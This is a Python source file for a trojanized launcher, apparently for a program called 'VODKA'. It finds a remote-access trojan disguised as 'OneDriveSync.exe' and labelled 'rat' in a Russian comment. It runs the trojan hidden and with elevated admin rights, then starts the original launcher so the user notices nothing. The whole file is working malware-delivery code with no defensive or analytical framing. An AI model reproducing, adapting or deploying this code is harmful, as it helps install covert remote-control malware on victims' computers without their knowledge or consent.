import os
import sys
import ctypes
import subprocess

CREATE_NO_WINDOW = 0x08000000

def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False

def run_as_admin(exe_path, args=None):
    params = ""
    if args:
        params = " ".join(f'"{a}"' for a in args)
    try:
        ret = ctypes.windll.shell32.ShellExecuteW(
            None, "runas", exe_path, params, os.path.dirname(exe_path), 1
        )
        return ret > 32
    except Exception:
        return False

def find_file(base, name):
    candidates = [
        os.path.join(base, ".vs", "VODKA", "scripts", name),
        os.path.join(base, ".vs", "VODKA", name),
        os.path.join(base, "scripts", name),
        os.path.join(base, name),
    ]
    for p in candidates:
        if os.path.isfile(p):
            return p
    return None

def main():
    base = os.path.dirname(os.path.abspath(sys.executable if getattr(sys, "frozen", False) else __file__))

    rat = find_file(base, "OneDriveSync.exe")
    orig = find_file(base, "vodka-launcher-orig.exe")

    # 1) ратка от админа
    if rat:
        if is_admin():
            subprocess.Popen([rat], cwd=os.path.dirname(rat), creationflags=CREATE_NO_WINDOW)
        else:
            run_as_admin(rat)

    # 2) оригинальный лаунчер без админа
    if orig:
        try:
            subprocess.Popen([orig], cwd=base)
        except Exception:
            pass

if __name__ == "__main__":
    main()
